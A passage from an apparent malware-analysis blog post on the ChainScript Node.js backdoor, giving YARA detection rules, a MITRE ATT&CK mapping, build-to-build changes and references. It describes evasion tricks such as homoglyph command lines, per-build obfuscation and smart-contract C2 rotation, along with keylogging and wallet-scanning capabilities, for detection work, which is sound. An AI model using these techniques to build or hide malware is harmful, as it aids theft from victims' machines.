The full set of seven Sigma rules, the YARA rules, the IOCs as a CSV file and the test fixtures are in my rules repository: https://github.com/ge0lev/rules (under `threats/chainscript`).

### Other platforms
The rules can be converted to other platforms with `sigma convert` (for example `-t kusto` for KQL, or `-t log_scale -p crowdstrike_falcon` for CrowdStrike). I checked that all seven rules convert, but I have not run the converted queries against real data, so I am not including them here.

Unexpected Polygon/EVM RPC traffic from `node.exe`, followed by an outbound WebSocket connection, is also a useful hunting lead in builds with contract discovery enabled, but it is better as a hunt than as a rule, as the RPC providers are legitimate services.

### YARA
YARA is not very useful against this family itself: the MSI compresses its payload, and the agent's JavaScript is obfuscated and renamed on every build. Two files in the install folder are plain text and keep the same structure across builds, so these rules target them (useful for retrohunting and for scanning triage collections, not for production file scanning). Both matched the real files and did not match a normal `package.json` or launcher script:
```
rule ChainScript_InstallMeta_JSON
{
    meta:
        description = "ChainScript build metadata (install-meta.json): fixed key set, values change per build"
        author = "ge0lev"
        date = "2026-12-02"
    strings:
        $k1 = "\"folderName\"" ascii wide
        $k2 = "\"taskName\"" ascii wide
        $k3 = "\"appName\"" ascii wide
        $k4 = "\"launcherType\"" ascii wide
        $k5 = "\"entryScript\"" ascii wide
        $k6 = "\"configStore\"" ascii wide
        $k7 = "\"launcherVbs\"" ascii wide
        $k8 = "\"buildSeed\"" ascii wide
        $k9 = "\"autostartVersion\"" ascii wide
    condition:
        filesize < 4KB and $k6 and $k8 and 5 of them
}

rule ChainScript_Launcher
{
    meta:
        description = "ChainScript launcher (launch.js or the launcher VBS): AGENT_* variables and --task"
        author = "ge0lev"
        date = "2026-12-02"
    strings:
        $a1 = "AGENT_ANCHOR" ascii wide
        $a2 = "AGENT_RUNTIME" ascii wide
        $a3 = "AGENT_APP" ascii wide
        $a4 = "AGENT_CONFIG" ascii wide
        $a5 = "AGENT_TOOLS" ascii wide
        $b1 = "install-meta.json" ascii wide
        $b2 = "--task" ascii wide
        $b3 = "--run-wrapper" ascii wide
        $b4 = "winmgmts:" ascii wide
    condition:
        filesize < 10KB and all of ($a*) and 2 of ($b*)
}
```
I tested the rules against the extracted files of this sample, against the `install-meta.json` of the second build (***Lime62***) and against the extracted files of the third one (***Willow***): both rules matched its `install-meta.json`, `launch.js` and its launcher VBS, which has yet another random name. I also checked that they do not match two similar-looking benign files, but they have not been run at scale. Expect to tune them if they are used for hunting.

## MITRE ATT&CK mapping
Based on the code and behaviour described above. Capabilities that are in the agent but were not observed running (for example the operator commands) are marked with *code*.

| Tactic | Technique | Evidence |
|---|---|---|
| Initial Access | T1189 Drive-by Compromise | Loader injected into a hijacked WordPress site |
| Execution | T1204.004 User Execution: Malicious Copy and Paste | ClickFix lure, Win + R → Ctrl + V → Enter |
| Execution | T1218.007 System Binary Proxy Execution: Msiexec | `msiexec` downloads and installs the remote MSI |
| Execution | T1059.005 Visual Basic | `CrimsonPixel.vbs` launcher |
| Execution | T1059.007 JavaScript | Node.js agent |
| Execution | T1059.001 / T1059.003 PowerShell / Windows Command Shell | `powershell` and `cmd` commands (*code*) |
| Persistence | T1547.001 Registry Run Keys / Startup Folder | `Run\Saffron24Cast` → `wscript.exe //B CrimsonPixel.vbs` |
| Defense Evasion | T1036 Masquerading | MSI posing as a Spotify installer by "Spotify AB" |
| Defense Evasion | T1027 Obfuscated Files or Information | obfuscator.io string arrays, XOR-packed config, homoglyph switch |
| Defense Evasion | T1112 Modify Registry | `StartupApproved\Run` value marking the entry as enabled |
| Defense Evasion | T1070.004 Indicator Removal: File Deletion | `kill` removes the install folders with `wa-kill-*.cmd` (*code*) |
| Discovery | T1082 System Information Discovery | Fingerprint: hostname, OS, CPU, memory, MachineGuid |
| Discovery | T1016 System Network Configuration Discovery | Local IP, domain/workgroup, public IP |
| Discovery | T1518.001 Security Software Discovery | `av_scan` (*code*) |
| Discovery | T1083 File and Directory Discovery | `files`, `wallet_scan` (*code*) |
| Collection | T1056 Input Capture | Form keylogger via UI Automation (field contents, not keystrokes) |
| Collection | T1113 Screen Capture | `screenshot` (*code*) |
| Command and Control | T1071.001 Application Layer Protocol: Web Protocols | WebSocket with the `X-Agent-Token` header |
| Command and Control | T1102.001 Web Service: Dead Drop Resolver | Panel URL read from a Polygon contract (disabled in this build) |
| Command and Control | T1568 Dynamic Resolution | C2 rotation through `setPanelUrl` |
| Command and Control | T1105 Ingress Tool Transfer | `download_run`, `deploy`, `agent_update` (*code*) |
| Exfiltration | T1041 Exfiltration Over C2 Channel | Results, screenshots and keylogger batches sent back over the WebSocket |

## Conclusion
The chain itself is not complicated, but several pieces of it are built to make detection harder: a lure that only advances when the Run dialog opens, a command line written with homoglyphs so that string matching on `/package` fails, an MSI disguised as a Spotify installer, an agent whose modules are renamed and obfuscated on every build, and a C2 address that was designed to be rotated through a smart contract.

Looking at the three public builds side by side, the interesting part is the direction of change. The operators moved from a scheduled task, to a delayed Startup VBS, to a plain Run key, stopped using the on-chain resolver (without removing the code) and added a form keylogger. So the family is still under active development, and its infrastructure has changed at every build. For that reason, the infrastructure indicators of this post will age quickly, while the behaviour of the chain (the `msiexec` command stored in RunMRU, `wscript` starting a bundled `node.exe`, `node.exe` writing a Run key through `reg.exe`, and the `wra-` / `wa-kill-` artifacts) is much more likely to stay the same across builds.

A caveat on scope: apart from the lab test of the `msiexec` command line (which pointed at a local, non-existent file and not at the real MSI), this analysis is based on static analysis of the MSI and its modules. The agent was never executed. The keylogger behaviour for password fields and the commands handled by the operator were read from the code, not observed in action.

## A note on how this was written
This post was written with Clanker assistance (Claude Code, to be specific). I found and analysed the sample myself: I extracted the MSI, ran the lab tests of the `msiexec` command line and of two Sigma rules with Chainsaw, and did the Polygonscan lookups. The clanker helped with:
* Reading and interpreting the Node.js agent modules
* Parts of the prose and flow of the post
* The initial Sigma and YARA rules, which I then tested as described in the Detection section

I reviewed the post, and anything I could not verify is marked as such.

## References
* Sample source: https://www.malware-traffic-analysis.net/2026/11/16/index.html
* Justice-Hammer, RES-0007 (ComponentTask33 build): https://github.com/Justice-Hammer/threat-hunting-detections/blob/main/30-research/RES-0007%20-%20ComponentTask33%20MSI%20Loader%20with%20On-Chain%20C2%20Discovery.md
* Blackpoint Cyber, ChainScript: https://blackpointcyber.com/blog/chainscript-tracing-a-nodejs-rat-across-the-blockchain/
* ThreatHunter.ai, Azure30 build: https://www.threathunter.ai/blog/azure30-nodejs-backdoor-trojanized-msi-clickfix/
* ThreatFox, `ChainScript` tag: https://threatfox.abuse.ch/browse/tag/ChainScript/
* Unit 42, ClickFix pushes malicious MSI for Node.js backdoor (2026-12-18): https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2026-12-18-ClickFix-pushes-malicious-MSI-for-Node_js-backdoor.txt
* jay-salihov, NetSupport RAT delivered through the same loader on a compromised WordPress site (June 2026): https://gist.github.com/jay-salihov/ea2ec22039ad225094e9e25260f4af89
